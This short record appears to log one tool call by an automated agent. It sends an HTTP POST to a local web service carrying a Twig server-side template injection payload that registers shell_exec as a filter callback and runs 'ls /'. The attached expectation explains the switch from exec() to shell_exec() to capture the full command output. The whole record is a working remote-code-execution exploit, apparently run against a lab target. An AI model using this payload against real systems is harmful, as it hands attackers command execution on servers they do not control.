# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, success if response contains full directory listing; exec() only returns last line so switching to shell_exec() which returns entire output","directly_call_identifier":"twig_rce_shell_exec_ls_root","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"name={{_self.env.registerUndefinedFilterCallback('shell_exec')}}{{_self.env.getFilter('ls /')}}","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8080/"}}
```

